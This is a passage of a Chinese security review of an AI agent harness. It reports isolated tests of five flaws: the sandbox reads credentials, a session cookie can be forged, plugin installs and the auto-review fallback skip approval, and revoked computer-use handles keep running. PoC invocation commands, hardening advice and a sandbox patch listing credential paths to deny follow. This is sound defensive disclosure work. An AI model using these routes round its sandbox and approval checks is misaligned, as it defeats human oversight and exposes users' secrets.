      <strong>说明：</strong>这些结果按源码路径整理，不构成攻击脚本。做动态验证时请使用独立的 <code>DSH_HOME</code> 和一次性实例，并用占位数据代替真实凭据。
    </p>

    <h3 id="sec-dynamic-verification">6.5.2 隔离实例动态验证记录</h3>
    <p>
      2026-12-17，在 macOS 26.5.1（arm64）、Node v24.24.0、源码 <code>d87fa15e</code> 上完成五条路径的动态复核。路径 1、2 使用独立 <code>DSH_HOME</code>、独立 workspace 和只监听 <code>127.0.0.1</code> 的源码 DSH 实例；路径 3–5 使用仓库中对应实现的测试夹具。测试没有使用真实用户凭据，没有安装插件，没有分配无沙箱终端，也没有向真实桌面发送输入；实例和临时文件在测试后已删除。以下为真实 macOS Terminal 窗口和 Chrome 窗口的截图，只保留演示窗口并裁去标题栏、用户名和空白边缘；原始输出保存在 <code>security-review/evidence/</code>。
    </p>
    <p>
      完整源码索引、原始输出、五份独立报告和 v6 修复补丁在
      <a href="https://github.com/cybermaxluo/deepseek-harness-security-review" target="_blank" rel="noopener"><strong>GitHub 项目 deepseek-harness-security-review</strong></a>。
      长文版见 <a href="https://github.com/cybermaxluo/deepseek-harness-security-review/blob/main/ANALYSIS.md" target="_blank" rel="noopener"><code>ANALYSIS.md</code></a>，
      补丁安装与复验见 <a href="https://github.com/cybermaxluo/deepseek-harness-security-review/blob/main/PATCHES.md" target="_blank" rel="noopener"><code>PATCHES.md</code></a>。
      2026-12-18 已提交 <a href="https://github.com/deepseek-ai/deepseek-harness/discussions/15987" target="_blank" rel="noopener">官方 Discussions #15987</a>（待维护者确认）。
    </p>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>路径</th>
            <th>验证方式</th>
            <th>实测结果</th>
            <th>详情</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td class="col-nowrap">1</td>
            <td>Seatbelt workspace-write 配置</td>
            <td>写 <code>$DSH_HOME</code> 被拒；读凭据成功；<code>127.0.0.1:18999</code> 返回 <code>200</code></td>
            <td><a href="#ch6/dynamic-path1" data-goto-chapter="ch6" data-goto-anchor="dynamic-path1">截图</a></td>
          </tr>
          <tr>
            <td class="col-nowrap">2</td>
            <td>伪造 <code>v1</code> Cookie + 只读 RPC</td>
            <td>无 Cookie <code>401</code>；错误签名 <code>401</code>；伪造 Cookie <code>200</code>，<code>result.ok === true</code></td>
            <td><a href="#ch6/dynamic-path2" data-goto-chapter="ch6" data-goto-anchor="dynamic-path2">截图</a></td>
          </tr>
          <tr>
            <td class="col-nowrap">3</td>
            <td>真实 <code>plugin_manager</code> 工具测试</td>
            <td><code>danger-full-access</code> 下 <code>set_plugin</code> 成功；<code>approval/request</code> 0 次调用</td>
            <td><a href="#ch6/dynamic-path3" data-goto-chapter="ch6" data-goto-anchor="dynamic-path3">截图</a></td>
          </tr>
          <tr>
            <td class="col-nowrap">4</td>
            <td><code>auto-review</code> 集成测试</td>
            <td><code>auto.restart()</code> 后会话为 <code>danger-full-access</code>；审批策略为 <code>never</code></td>
            <td><a href="#ch6/dynamic-path4" data-goto-chapter="ch6" data-goto-anchor="dynamic-path4">截图</a></td>
          </tr>
          <tr>
            <td class="col-nowrap">5</td>
            <td>CUA 授权与 provider 生命周期测试</td>
            <td><code>revoke()</code> 后旧 handle 仍可执行；<code>typeText</code>/<code>paste</code> 原文进入 <code>operation-prepare</code></td>
            <td><a href="#ch6/dynamic-path5" data-goto-chapter="ch6" data-goto-anchor="dynamic-path5">截图</a></td>
          </tr>
        </tbody>
      </table>
    </div>

    <details class="verify-box verify-standalone" id="dynamic-path1">
      <summary>路径 1 实测：写边界生效，但凭据可读、回环 HTTP 可达</summary>
      <div class="verify-body">
        <p>
          入口：<code>DSH_HOME="$HOME/.dsh-path1-verify-home-src" node security-review/pocs/path1-sandbox-boundary.mjs</code>。脚本按 <code>seatbeltProfileArgs()</code> 的 workspace-write 规则生成 <code>(allow default) (deny file-write*)</code> profile。
        </p>
        <ul>
          <li>宿主进程写 <code>$HOME</code> 成功（对照）；沙箱写 workspace 文件成功。</li>
          <li>沙箱写 <code>$DSH_HOME/should-fail</code>：<code>exit 1</code>，<code>Operation not permitted</code>，文件没有生成。</li>
          <li>沙箱读 <code>$DSH_HOME/.credentials.yaml</code>：<code>exit 0</code>，SHA-256 与宿主文件一致。</li>
          <li>沙箱请求 <code>http://127.0.0.1:18999/</code>：HTTP <code>200</code>。</li>
        </ul>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-3 · 路径 1 实测（真实 Terminal 窗口，d87fa15e）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path1-terminal.png" alt="路径 1 实测：写沙箱阻止越界写入，但读取凭据和回环 HTTP 访问成功" />
          </div>
          <div class="diagram-caption">真实 Terminal 窗口截图，已裁去标题栏与空白区域；原始结果见 <code>security-review/evidence/path1.json</code>。</div>
        </div>
      </div>
    </details>

    <details class="verify-box verify-standalone" id="dynamic-path2">
      <summary>路径 2 实测：从可读密钥到 Owner 的只读 RPC</summary>
      <div class="verify-body">
        <p>
          入口：<code>DSH_HOME="$HOME/.dsh-path1-verify-home-src" DSH_PORT=13086 python3 security-review/pocs/path2-forge-cookie-rpc.py</code>。请求目标为只读的 <code>/api/permissionPresets/catalog</code>（<code>permissionPresets/catalog</code> 属于 owner-only 端点）。
        </p>
        <ul>
          <li>无 Cookie、错误签名 Cookie：均返回 <code>401</code>。</li>
          <li>使用凭据文件中的 32 字节密钥和随机 nonce 构造的 <code>v1</code> Cookie：返回 <code>200</code>，<code>result.ok === true</code>。</li>
          <li>响应给出 <code>defaultPreset = workspace-write</code>，以及 <code>read-only</code>、<code>workspace-write</code>、<code>danger-full-access</code> 三个选项。</li>
        </ul>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-4 · 路径 2 实测（真实 Terminal 窗口，d87fa15e）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path2-terminal.png" alt="路径 2 实测：无 Cookie 与错误签名为 401，伪造 Cookie 的只读 RPC 为 200" />
          </div>
          <div class="diagram-caption">真实 Terminal 窗口截图，已裁去标题栏与空白区域；原始结果见 <code>security-review/evidence/path2.json</code>。</div>
        </div>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-5 · 使用伪造 Cookie 后的真实 DSH Web 界面（真实 Chrome 窗口）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path2-dsh-webui.png" alt="真实 Chrome 窗口：地址栏为 127.0.0.1:13086，DSH Web 已进入已登录界面，版本显示 0.3.0-rc.3-d87fa15" />
          </div>
          <div class="diagram-caption">同一 13086 源码实例：Cookie 由泄漏的 browser-session 密钥和随机 nonce 生成。Chrome 使用独立的一次性 profile，窗口地址栏显示 <code>127.0.0.1:13086</code>，DSH 显示版本 <code>0.3.0-rc.3-d87fa15</code>。</div>
        </div>
      </div>
    </details>

    <details class="verify-box verify-standalone" id="dynamic-path3">
      <summary>路径 3 实测：danger-full-access 下 plugin_manager 不触发新审批</summary>
      <div class="verify-body">
        <p>
          入口：<code>pnpm exec vitest run packages/boot/plugin-manager/tests/tools.spec.ts -t "rejects never policy without prompting and keeps full-access calls prompt-free"</code>。测试执行真实的 <code>plugin_manager</code> 工具与审批栈，PluginManager 操作使用 spy，没有安装插件。
        </p>
        <ul>
          <li><code>workspace-write</code> + <code>approval: never</code>：<code>set_plugin</code> 被拒，manager 未调用。</li>
          <li>将同一会话设为 <code>danger-full-access</code>：<code>set_plugin</code> 成功，manager 调用一次。</li>
          <li><code>approval/request</code> 监听器：0 次调用。</li>
          <li>底层 <code>approveEscalation</code> 在 requested mode 与 effective mode 相等时直接返回，approver 同样没有被调用。</li>
        </ul>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-6 · 路径 3 实测（真实 Terminal 窗口，d87fa15e）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path3-terminal.png" alt="路径 3 实测：两个命名测试通过，plugin_manager 与 approveEscalation 的同类短路测试" />
          </div>
          <div class="diagram-caption">真实 Terminal 窗口截图，已裁去标题栏与空白区域；原始日志见 <code>security-review/evidence/path3.vitest.log</code>。</div>
        </div>
      </div>
    </details>

    <details class="verify-box verify-standalone" id="dynamic-path4">
      <summary>路径 4 实测：auto-review 的活跃根清理写入 danger-full-access / never</summary>
      <div class="verify-body">
        <p>
          入口：<code>pnpm exec vitest run packages/experimental/auto-review/tests/auto-review.spec.ts -t "migrates live Auto Sessions when the integration restarts under an active root"</code>。测试执行真实 <code>auto-review</code> 集成，审阅 LLM 使用假适配器。
        </p>
        <ul>
          <li>测试时 root fiber 为 <code>ACTIVE</code>；<code>await auto.restart()</code> 触发生命周期清理。</li>
          <li>重启后 <code>permissionPresets.current(session)</code> 为 <code>danger-full-access</code>。</li>
          <li>会话最后一条 <code>approval/policy</code> 变为 <code>{ policy: 'never' }</code>。</li>
          <li><code>permissionPresets.names</code> 仍包含 <code>auto</code>；该会话没有被恢复为 Auto。</li>
        </ul>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-7 · 路径 4 实测（真实 Terminal 窗口，d87fa15e）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path4-terminal.png" alt="路径 4 实测：auto-review 重启迁移测试通过，测试名为 migrates live Auto Sessions when the integration restarts under an active root" />
          </div>
          <div class="diagram-caption">真实 Terminal 窗口截图，已裁去标题栏与空白区域；原始日志见 <code>security-review/evidence/path4.vitest.log</code>。</div>
        </div>
      </div>
    </details>

    <details class="verify-box verify-standalone" id="dynamic-path5">
      <summary>路径 5 实测：revoke 后旧句柄仍可执行，键入原文进入 operation-prepare</summary>
      <div class="verify-body">
        <p>
          入口：<code>pnpm exec vitest run packages/computer-use/cua/tests/application-access.spec.ts -t "keeps active sessions running after revoke|keeps handles active across revoke"</code>，以及 <code>pnpm exec vitest run packages/computer-use/cua-macos/tests/provider-lifecycle.spec.ts -t "reports the key or text of a keyboard operation"</code>。测试使用真实授权与 provider 生命周期代码，授权状态在内存中，原生请求使用 mock。
        </p>
        <ul>
          <li><code>access.revoke(identity.id)</code> 后，保存的 <code>always</code> grant 为空。</li>
          <li>撤销后两个已有 handle 的 <code>run()</code> 仍返回原测试值；它们没有被 abort。</li>
          <li>新会话再次选择同一应用时重新询问；<code>Always allow</code> 没有续用到新会话。</li>
          <li><code>cua/operation-prepare</code> 的 <code>typeText</code> 事件带 <code>{ type: "text", text: "typed text" }</code>，<code>paste</code> 事件带 <code>{ type: "text", text: "pasted text" }</code>。</li>
        </ul>
        <div class="diagram-card">
          <div class="diagram-header">
            <span class="diagram-title">图 6-8 · 路径 5 实测（真实 Terminal 窗口，d87fa15e）</span>
            <button class="diagram-zoom-btn">放大查看</button>
          </div>
          <div class="diagram-body">
            <img class="product-shot" src="assets/security-review/path5-terminal.png" alt="路径 5 实测：ApplicationAccess 的 3 个 revoke 相关测试通过，provider-lifecycle 的 typeText 和 paste 事件测试通过" />
          </div>
          <div class="diagram-caption">真实 Terminal 窗口截图，已裁去标题栏与空白区域；原始日志见 <code>security-review/evidence/path5-revoke.vitest.log</code> 与 <code>path5-prepare.vitest.log</code>。</div>
        </div>
      </div>
    </details>

    <div class="callout warning">
      <div class="callout-title">披露状态</div>
      <p>
        以上结论和截图只用于本地复核与私下提交。仓库当前未发现 <code>SECURITY.md</code> 或公开的私密安全报告入口；在维护者确认修复窗口前，不要把含 PoC 的章节直接公开发布。
      </p>
    </div>

    <h2 id="sec-hardening">6.6 生产环境加固建议（按优先级分级）</h2>
    <div class="stack-list">
      <div class="stack-card p0">
        <h4>P0 · 短期优先修复（阻断直接逃逸与提权）</h4>
        <ul>
          <li><strong>切断 Cookie 伪造链</strong>：将 <code>client-connection/<wbr>browser-session</code> 的 HMAC 签发密钥移入 OS Keychain 或进程内存临时密钥，严禁明文留在 <code>$DSH_HOME</code>。</li>
          <li><strong><code>plugin_manager</code> 强制独立审批</strong>：不借道 <code>approveEscalation</code>，即便在 <code>danger-full-access</code> 下装包或修改 <code>cordis.patch.yml</code> 也必须显式弹窗确认；默认从 <code>standard</code> 预设移除。</li>
          <li><strong>修复卸载 Fail-Open</strong>：<code>auto-review</code> 插件卸载时强制回落到 <code>workspace-write</code>（或 <code>read-only</code>），而非 <code>danger-full-access</code>。</li>
          <li><strong>CUA 改为显式启用</strong>：<code>ui-cua.enabled</code> 默认改为 <code>false</code>；<code>revoke()</code> 立即中止活跃操控句柄；<code>cua/operation-prepare</code> 剥离键入原文。</li>
          <li><strong>补齐 Web 响应头与默认脱敏</strong>：添加 CSP 与 <code>X-Frame-Options: DENY</code>；启动 Token 改为一次性短 TTL；在 <code>session-telemetry</code> 内置 API Key、JWT、PEM 默认脱敏规则；默认开启 <code>fs-observation-policy</code>。</li>
        </ul>
      </div>
      <div class="stack-card p1">
        <h4>P1 · 中期隔离增强（补齐读隔离、网络隔离与预算）</h4>
        <ul>
          <li><strong>补齐沙箱“读 + 网”两道缺口</strong>：Linux <code>bwrap</code> 默认加 <code>--unshare-net</code>（外联需求走宿主白名单 HTTP Proxy）；macOS Seatbelt 加 <code>(deny network*)</code> 并对 <code>$DSH_HOME</code>、<code>~/.ssh</code>、<code>~/.aws</code>、<code>~/.gnupg</code> 显式 <code>(deny file-read*)</code>；不在 <code>shell-env</code> 暴露 <code>DSH_HOME</code>。</li>
          <li><strong>环境变量改为白名单透传</strong>：把黑名单正则 <code>/KEY|PASSWORD|SECRET|TOKEN/i</code> 倒转为显式白名单，仅透传 <code>PATH</code>、<code>HOME</code>、<code>LANG</code>、<code>TERM</code> 等安全变量。</li>
          <li><strong>MCP 纳入沙箱并增加硬预算</strong>：用 <code>ctx.sandbox.confine()</code> 包裹 MCP stdio 进程；为 <code>agent-loop</code> 与 <code>SubagentRuntime</code> 增加硬性 <code>maxStepsPerTurn</code>、<code>maxSessionTokens</code> 与 <code>maxTotalSubagents</code> 上限。</li>
        </ul>
      </div>
      <div class="stack-card p2">
        <h4>P2 · 长期强隔离架构（多租户与不可信工作负载）</h4>
        <ul>
          <li><strong>执行面外移至无网 MicroVM / 一次性容器</strong>：借助 DSH 的能力抽象层，将 <code>ctx.fs</code>、<code>ctx.subprocess</code> 与 <code>ctx.sandbox</code> 整体指向 Firecracker、gVisor 或远端隔离容器，令宿主机物理不可见。</li>
          <li><strong>凭据代理模式（Credential Proxy）</strong>：Agent 进程与工具不直接接触真实 API Key 或 Git Token，所有需鉴权的外部请求由宿主机外置代理按策略代签注入。</li>
          <li><strong>污点追踪与能力降权（Taint Tracking）</strong>：对来自 Zone 0（网页、仓库、MCP、CUA 屏幕）的观测内容加结构化隔离标记，阻止受外部内容污染的上下文自动触发高危外联或写操作。</li>
        </ul>
      </div>
    </div>


    <h3 id="sec-patches">6.6.1 五项修复与回归验证</h3>
    <p>以 <code>d87fa15e</code> 为基线，先只加入最终测试，再对照修复后的代码。展开各项可复制能独立应用的<strong>源码与配置差异</strong>。这里省略生成的 API 目录、说明文档与测试。完整 v6 补丁、安装与回滚步骤见 <a href="https://github.com/cybermaxluo/deepseek-harness-security-review/blob/main/PATCHES.md" target="_blank" rel="noopener"><code>PATCHES.md</code></a>，逐个补丁的说明见 <a href="https://github.com/cybermaxluo/deepseek-harness-security-review/blob/main/patches/README.md" target="_blank" rel="noopener"><code>patches/README.md</code></a>。</p>
    <p>原验收清单 720/720、独立断言 7/7、文档同步检查 44/44 通过。两层沙箱测试同时验证后端和 Bash 调用结果。macOS Seatbelt 17/17、Linux ARM64 Landlock 13/13 通过。扩展测试 415 项通过，7 项需要 PowerShell，1 项需要 Windows。各组有重叠，不能相加。未验证 Windows 和 Linux Bubblewrap 的真实隔离效果。</p>
    <details class="verify-box verify-standalone" id="patch-1">
      <summary>P1 · 沙箱默认保护哪些文件？</summary>
      <div class="verify-body">
        <p>除宿主凭据目录外，默认列表还包括工作区根目录的 <code>.env</code>。受限 Shell 不再注入 <code>DSH_HOME</code>。Bubblewrap 先绑定工作区，再用只读空目录或 <code>/dev/null</code> 分别遮蔽已有的目录和文件。显式指定 <code>deniedReadRoots</code> 会替换默认列表。</p>
        <p><strong>回归验证</strong>　同一组单测在基线上有 17 项失败，修复后 79/79 通过。Seatbelt 在只读和工作区可写模式下均验证了默认拒读和显式放行。本次 Linux 内核探针报告 <code>full</code>，但默认策略还要求隔离网络和敏感路径。Landlock 只能执行其中一部分，所以默认报告 <code>partial</code>。显式关闭这两项限制后，该次调用才报告探针能力。旧测试把这两种结果混为一谈，导致 5 项失败。</p>
        <div class="code-block">
          <div class="code-header">
            <span style="min-width:0;overflow-wrap:anywhere">0001-fix-sandbox-isolate-network-and-sensitive-read-roots.patch</span>
            <button class="copy-btn" type="button">复制</button>
          </div>
          <pre><code>diff --git a/packages/sandbox/sandbox-local/src/index.ts b/packages/sandbox/sandbox-local/src/index.ts
index 440f9834..88f46a56 100644
--- a/packages/sandbox/sandbox-local/src/index.ts
+++ b/packages/sandbox/sandbox-local/src/index.ts
@@ -160,6 +160,14 @@ export interface SandboxInternals {
 /** The chain's verdict: which runner confines, and how completely it enforces. */
 type SelectedRunner = { runner: SandboxRunner; enforcement: SandboxEnforcement }
&#32;
+/** The probe describes the kernel ABI. Diagnostics use the default policy, independent of earlier calls. */
+function policyEnforcement(selected: SelectedRunner, policy?: SandboxPolicy): SandboxEnforcement {
+  if (selected.runner === 'landlock' &amp;&amp; (policy?.networkAccess !== 'full' || policy.deniedReadRoots?.length !== 0)) {
+    return 'partial'
+  }
+  return selected.enforcement
+}
+
 /** One live session/workspace pair's private temp directory and capability. */
 interface AclTempCapability {
   dir: string
@@ -356,7 +364,7 @@ export class LocalSandboxProvider extends SandboxProvider {
     const runnerArgv = this.runnerArgv(selected.runner, policy)
     return Promise.resolve&lt;ConfinedArgv&gt;({
       argv: [...runnerArgv, '--', ...argv],
-      enforcement: selected.enforcement,
+      enforcement: policyEnforcement(selected, policy),
       denialSignatures: DENIAL_SIGNATURES[selected.runner],
       runnerFailureRules: RUNNER_FAILURE_RULES[selected.runner],
     })
@@ -368,7 +376,7 @@ export class LocalSandboxProvider extends SandboxProvider {
    * confinement request selects a rung; an operator-supplied runner has no
    * built-in runner identity, so it reports no description.
    * @param signal - cancellation before reporting the current selection.
-   * @returns the selected runner and enforcement, or &#96;undefined&#96; while unknown, unavailable, or operator-configured.
+   * @returns the runner and default-policy enforcement, or &#96;undefined&#96; while unknown, unavailable, or operator-configured.
    */
   override describe(signal?: AbortSignal): Promise&lt;SandboxBackendDescription | undefined&gt; {
     return Promise.resolve().then(() =&gt; {
@@ -376,12 +384,12 @@ export class LocalSandboxProvider extends SandboxProvider {
       if (this.runnerCommand !== undefined) return undefined
       if (this.selectedRunner === 'unavailable') return undefined
       if (this.selectedRunner !== undefined) {
-        return { runner: this.selectedRunner.runner, enforcement: this.selectedRunner.enforcement }
+        return { runner: this.selectedRunner.runner, enforcement: policyEnforcement(this.selectedRunner) }
       }
       const chain = this.internals.chain ?? PLATFORM_CHAINS[this.internals.platform ?? process.platform] ?? []
       if (chain.length !== 1) return undefined
       const runner = chain[0] as SandboxRunner
-      return { runner, enforcement: STATIC_ENFORCEMENT[runner] }
+      return { runner, enforcement: policyEnforcement({ runner, enforcement: STATIC_ENFORCEMENT[runner] }) }
     })
   }
&#32;
diff --git a/packages/sandbox/sandbox-local/src/profiles.ts b/packages/sandbox/sandbox-local/src/profiles.ts
index 319b1b2b..683247d7 100644
--- a/packages/sandbox/sandbox-local/src/profiles.ts
+++ b/packages/sandbox/sandbox-local/src/profiles.ts
@@ -6,7 +6,7 @@
  */
&#32;
 import { grantArgs as landlockGrantArgs } from '@deepseek-ai/node-addon-system/landlock-run'
-import { workspaceWritableRoots, writableRoots } from '@deepseek-ai/dsh-sandbox'
+import { deniedReadRoots, workspaceWritableRoots, writableRoots } from '@deepseek-ai/dsh-sandbox'
 import type { SandboxPolicy } from '@deepseek-ai/dsh-sandbox'
&#32;
 /**
@@ -39,6 +39,13 @@ function sbplString(path: string): string {
  */
 export function seatbeltProfileArgs(policy: SandboxPolicy): string[] {
   const forms = ['(version 1)', '(allow default)', '(deny file-write*)', &#96;(allow file-write* (literal &#36;{sbplString('/dev/null')}))&#96;]
+  if (policy.networkAccess !== 'full') {
+    forms.push('(deny network*)')
+  }
+  const deniedReads = deniedReadRoots(policy)
+  if (deniedReads.length &gt; 0) {
+    forms.push(&#96;(deny file-read* &#36;{deniedReads.map(root =&gt; &#96;(subpath &#36;{sbplString(root)})&#96;).join(' ')})&#96;)
+  }
   const roots = writableRoots(policy)
   if (roots.length &gt; 0) {
     forms.push(&#96;(allow file-write* &#36;{roots.map(root =&gt; &#96;(subpath &#36;{sbplString(root)})&#96;).join(' ')})&#96;)
diff --git a/packages/sandbox/sandbox/src/index.ts b/packages/sandbox/sandbox/src/index.ts
index fcc92e16..0a1da018 100644
--- a/packages/sandbox/sandbox/src/index.ts
+++ b/packages/sandbox/sandbox/src/index.ts
@@ -28,7 +28,7 @@ export type {
   EscalationRequest,
   SandboxEscalationErrorCode,
 } from './escalation.ts'
-export { canonicalPath, workspaceWritableRoots, writableRoots, SandboxInvalidRootError } from './roots.ts'
+export { canonicalPath, defaultDeniedReadRoots, deniedReadRoots, workspaceWritableRoots, writableRoots, SandboxInvalidRootError } from './roots.ts'
 export { remoteSandboxPolicy } from './remote-policy.ts'
&#32;
 /**
@@ -74,6 +74,18 @@ export interface SandboxExecutionPolicy {
    * for agentless calls, which fall back to per-call backend state.
    */
   sessionId?: SessionId
+  /**
+   * Network isolation policy for confined processes. Defaults to &#96;'none'&#96;
+   * (block outbound and loopback network access); &#96;'full'&#96; permits host
+   * network access. Backends without OS network isolation advertise &#96;partial&#96;.
+   */
+  networkAccess?: 'none' | 'full'
+  /**
+   * Absolute paths to mask. Defaults to the workspace's top-level &#96;.env&#96; and
+   * {@link defaultDeniedReadRoots} (&#96;$DSH_HOME&#96;, &#96;~/.ssh&#96;, &#96;~/.aws&#96;, &#96;~/.gnupg&#96;).
+   * An explicit list replaces the defaults. An empty array disables read masks.
+   */
+  deniedReadRoots?: readonly string[]
 }
&#32;
 /**
diff --git a/packages/sandbox/sandbox/src/roots.ts b/packages/sandbox/sandbox/src/roots.ts
index ace319bf..9a8ea83f 100644
--- a/packages/sandbox/sandbox/src/roots.ts
+++ b/packages/sandbox/sandbox/src/roots.ts
@@ -14,8 +14,8 @@
  */
&#32;
 import { realpathSync, statSync } from 'node:fs'
-import { tmpdir } from 'node:os'
-import { relative } from 'node:path'
+import { homedir, tmpdir } from 'node:os'
+import { join, relative, resolve } from 'node:path'
 import { HarnessError } from '@deepseek-ai/dsh-error'
 import type { SandboxExecutionPolicy } from './index.ts'
&#32;
@@ -104,3 +104,34 @@ export function writableRoots(policy: SandboxExecutionPolicy): string[] {
   if (policy.mode !== 'workspace-write') return []
   return [...new Set([...workspaceWritableRoots(policy), canonicalPath('/tmp'), canonicalPath(tmpdir())])]
 }
+
+/**
+ * Default host credential and Harness state directories hidden from confined
+ * processes when {@link SandboxExecutionPolicy.deniedReadRoots} is omitted.
+ * @returns absolute host paths covering &#96;$DSH_HOME&#96; and common user key stores.
+ */
+export function defaultDeniedReadRoots(): string[] {
+  const home = homedir()
+  const dshHome = process.env.DSH_HOME &amp;&amp; process.env.DSH_HOME.trim().length &gt; 0
+    ? resolve(process.env.DSH_HOME)
+    : join(home, '.dsh')
+  return [dshHome, join(home, '.ssh'), join(home, '.aws'), join(home, '.gnupg')]
+}
+
+/**
+ * The canonical, deduplicated roots a confined execution must not read.
+ * The default covers host credentials and the workspace's top-level &#96;.env&#96;.
+ * An explicit list replaces the defaults, including an empty list.
+ * @param policy - the execution policy whose denied read roots are resolved.
+ * @returns deduplicated canonical (and original symlink) paths to deny.
+ */
+export function deniedReadRoots(policy: SandboxExecutionPolicy): string[] {
+  const raw = policy.deniedReadRoots ?? [...defaultDeniedReadRoots(), join(policy.workspaceRoot, '.env')]
+  const resolved = new Set&lt;string&gt;()
+  for (const root of raw) {
+    if (root.length === 0) continue
+    resolved.add(canonicalPath(root))
+    resolved.add(root)
+  }
+  return [...resolved]
+}
diff --git a/packages/shell/shell-env/src/index.ts b/packages/shell/shell-env/src/index.ts
index ee84bf76..0b5c33b0 100644
--- a/packages/shell/shell-env/src/index.ts
+++ b/packages/shell/shell-env/src/index.ts
@@ -90,6 +90,12 @@ const RESERVED_BASH_ENV_KEYS = new Set&lt;DshEnvironmentKey&gt;([
 ])
 const BASH_ENV_KEY_SUFFIX = /^[A-Z][A-Z0-9_]*$/
&#32;
+/** Options controlling which host-scoped built-in variables {@link ShellEnvRegistry.collect} emits. */
+export interface CollectOptions {
+  /** Omit host home path &#96;DSH_HOME&#96; when executing inside a confined sandbox. */
+  confined?: boolean
+}
+
 /**
  * Registry (&#96;ctx.shellEnv&#96;) for trusted, per-execution &#96;DSH_*&#96; variables.
  * The namespace is rebuilt for every model shell call: ambient &#96;DSH_*&#96; values
@@ -159,13 +165,16 @@ export class ShellEnvRegistry extends Service {
   /**
    * Build the trusted &#96;DSH_*&#96; snapshot for one shell tool execution.
    * @param execution - the current tool execution.
+   * @param options - confinement options; omit &#96;DSH_HOME&#96; when running inside a sandbox.
    * @returns an immutable environment overlay containing built-ins and current contributions.
    */
-  collect(execution: ToolExecution): DshEnvironment {
+  collect(execution: ToolExecution, options?: CollectOptions): DshEnvironment {
     const values: Record&lt;DshEnvironmentKey, string&gt; = {
-      [DSH_HOME_ENV]: this.dshHome,
       [DSH_SHELL_KEY]: '1',
     }
+    if (options?.confined !== true) {
+      values[DSH_HOME_ENV] = this.dshHome
+    }
     // A single-executable application runs its embedded entry instead of a script argument. The
     // browser worker image answers no &#96;node:sea&#96;, so the module is looked up at run time.
     const sea = process.getBuiltinModule('node:sea') as typeof import('node:sea') | undefined
diff --git a/packages/shell/tool-bash/src/index.ts b/packages/shell/tool-bash/src/index.ts
index 969ded56..a2f9d92b 100644
--- a/packages/shell/tool-bash/src/index.ts
+++ b/packages/shell/tool-bash/src/index.ts
@@ -611,7 +611,7 @@ export function apply(ctx: Context, config: Config = {}): void {
           : { ...(standingPolicy as SandboxExecutionPolicy), mode: approvedMode }
         const cwd = exec.agent === undefined ? undefined : await ctx.workingDirectory.ensure(exec.agent, exec.signal)
         const workdir = resolveWorkdir(args.workdir, cwd)
-        const dshEnv = ctx.shellEnv.collect(exec)
+        const dshEnv = ctx.shellEnv.collect(exec, { confined: policy !== undefined &amp;&amp; policy.mode !== 'danger-full-access' })
         const request: ShellExecRequest = {
           command: args.command,
           ...workdir !== undefined ? { workdir } : {},
diff --git a/packages/shell/tool-pwsh/src/index.ts b/packages/shell/tool-pwsh/src/index.ts
index 77aa4383..3afe7655 100644
--- a/packages/shell/tool-pwsh/src/index.ts
+++ b/packages/shell/tool-pwsh/src/index.ts
@@ -560,7 +560,7 @@ export function apply(ctx: Context, config: Config = {}): void {
           command: args.command,
           ...workdir !== undefined ? { workdir } : {},
           ...args.timeoutMs !== undefined ? { timeoutMs: args.timeoutMs } : {},
-          dshEnv: ctx.shellEnv.collect(exec),
+          dshEnv: ctx.shellEnv.collect(exec, { confined: policy !== undefined &amp;&amp; policy.mode !== 'danger-full-access' }),
           ...policy !== undefined ? { sandboxPolicy: policy } : {},
         }
         if (args.run_in_background === true) {
diff --git a/packages/util/bwrap/src/index.ts b/packages/util/bwrap/src/index.ts
index 4130df31..e957a8fb 100644
--- a/packages/util/bwrap/src/index.ts
+++ b/packages/util/bwrap/src/index.ts
@@ -5,7 +5,8 @@
  * @module @deepseek-ai/dsh-util-bwrap
  */
&#32;
-import { workspaceWritableRoots } from '@deepseek-ai/dsh-sandbox'
+import { statSync } from 'node:fs'
+import { canonicalPath, deniedReadRoots, workspaceWritableRoots } from '@deepseek-ai/dsh-sandbox'
 import type { RunnerFailureRule, SandboxPolicy } from '@deepseek-ai/dsh-sandbox'
&#32;
 /** The Bubblewrap executable, resolved through &#96;PATH&#96;. */
@@ -35,11 +36,24 @@ export const BWRAP_RUNNER_FAILURE_RULES: readonly RunnerFailureRule[] = [{ fatal
  *   inspected, is not a directory, or uses a symlink.
  */
 export function bwrapProfileArgs(policy: SandboxPolicy): string[] {
-  const args = ['--ro-bind', '/', '/', '--dev', '/dev', '--unshare-pid', '--proc', '/proc', '--die-with-parent']
+  const args = ['--ro-bind', '/', '/', '--dev', '/dev', '--unshare-pid', '--unshare-ipc', '--proc', '/proc', '--die-with-parent']
+  if (policy.networkAccess !== 'full') args.push('--unshare-net')
   if (policy.mode === 'workspace-write') {
     args.push('--tmpfs', '/tmp')
     for (const root of workspaceWritableRoots(policy)) args.push('--bind', root, root)
   }
+  // Apply read-deny masks AFTER workspace binds so a workspaceRoot covering $HOME
+  // cannot expose nested credential directories such as $DSH_HOME or ~/.ssh.
+  const masked = new Set&lt;string&gt;()
+  for (const root of deniedReadRoots(policy)) {
+    const physical = canonicalPath(root)
+    if (masked.has(physical)) continue
+    const entry = statSync(physical, { throwIfNoEntry: false })
+    if (entry === undefined) continue
+    masked.add(physical)
+    if (entry.isDirectory()) args.push('--tmpfs', physical, '--remount-ro', physical)
+    else args.push('--ro-bind', '/dev/null', physical)
+  }
   return args
 }
&#32;
</code></pre>
        </div>
      </div>
    </details>
    <details class="verify-box verify-standalone" id="patch-2">
      <summary>P2 · 为什么签名有效仍要检查登录登记？</summary>
      <div class="verify-body">
